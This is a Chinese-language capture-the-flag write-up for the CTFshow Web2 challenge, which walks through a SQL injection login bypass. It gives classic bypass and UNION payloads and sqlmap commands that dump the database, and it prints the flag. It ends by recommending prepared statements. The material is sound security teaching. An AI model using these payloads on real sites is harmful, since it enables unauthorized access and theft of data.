# CTFshow — Web2 SQL 注入登录绕过

![CTF](https://img.shields.io/badge/CTF-ctf.show-blue)
![Category](https://img.shields.io/badge/Category-Web-orange)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![Flag](https://img.shields.io/badge/Flag-ctfshow%7B9a372e32--f6c1--44c7--a199--7373c7266c1b%7D-brightgreen)

## 目录

- [题目概述](#题目概述)
- [侦察](#侦察)
- [漏洞分析](#漏洞分析)
- [漏洞利用](#漏洞利用)
- [Flag](#flag)
- [总结与收获](#总结与收获)

---

## 题目概述

打开页面是一个用户名 + 密码登录框，目标是找到 SQL 注入点，提取数据库中的 Flag。

题目考点：
- SQL 注入识别与分类
- UNION 联合查询注入
- sqlmap 自动化利用

---

## 侦察

页面为标准登录表单，POST 参数为 `username` 和 `password`，后端为 PHP + MySQL（MariaDB）+ Nginx。

```
web application technology: Nginx 1.20.1, PHP 7.3.11
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
```

先用单引号测试是否存在注入：

```
username=admin'
```

服务器返回异常响应，确认注入点存在于 `username` 字段。

---

## 漏洞分析

尝试经典登录绕过 payload：

```sql
' OR '1'='1'--+
```

页面返回 `欢迎你，ctfshow`，说明注入成功，查询逻辑大致为：

```sql
SELECT username FROM users WHERE username='$input' AND password='$pass'
```

进一步探测 UNION 注入列数，发现结果集为 **3 列**，第 2 列可回显数据：

```
sqlmap identified injection type: UNION query (NULL) - 3 columns
```

---

## 漏洞利用

使用 sqlmap 自动化枚举数据库结构，执行如下步骤：

### 1. 枚举所有数据库

```bash
sqlmap -u '<target_url>' \
  --data='username=admin&password=123' \
  --batch --dbs
```

```
available databases [6]:
[*] ctftraining
[*] information_schema
[*] mysql
[*] performance_schema
[*] test
[*] web2
```

### 2. 枚举 `web2` 库的表

```bash
sqlmap -u '<target_url>' \
  --data='username=admin&password=123' \
  --batch -D web2 --tables
```

```
[2 tables]
| flag  |
| users |
```

### 3. Dump `flag` 表

```bash
sqlmap -u '<target_url>' \
  --data='username=admin&password=123' \
  --batch -D web2 -T flag --dump
```

```
Table: flag
[1 entry]
| flag                                           |
| ctfshow{9a372e32-f6c1-44c7-a199-7373c7266c1b} |
```

---

## Flag

```
ctfshow{9a372e32-f6c1-44c7-a199-7373c7266c1b}
```

---

## 总结与收获

### 考点拆解

| 考点 | 关键点 |
|------|--------|
| 注入识别 | 单引号触发异常 + 登录绕过 payload 验证 |
| 注入类型判断 | UNION 注入（3 列）+ 时间盲注双重确认 |
| 信息收集 | `information_schema` 枚举库 → 表 → 列 → 数据 |
| 工具使用 | sqlmap `--dbs` → `--tables` → `--dump` 三步走 |

### 核心教训

> **用户输入未经过滤直接拼接 SQL 语句是最基础的安全漏洞。** 正确的防御方式是使用预编译语句（Prepared Statement）或参数化查询，而非过滤特殊字符。

### 手动验证 payload（无需工具）

登录绕过，直接以 `ctfshow` 用户身份登录：

```
username=' OR '1'='1'--+
password=（任意）
```

提取数据库名：

```sql
' UNION SELECT NULL,database(),NULL--+
```

提取表名：

```sql
' UNION SELECT NULL,group_concat(table_name),NULL
  FROM information_schema.tables
  WHERE table_schema=database()--+
```

提取 Flag：

```sql
' UNION SELECT NULL,flag,NULL FROM flag--+
```
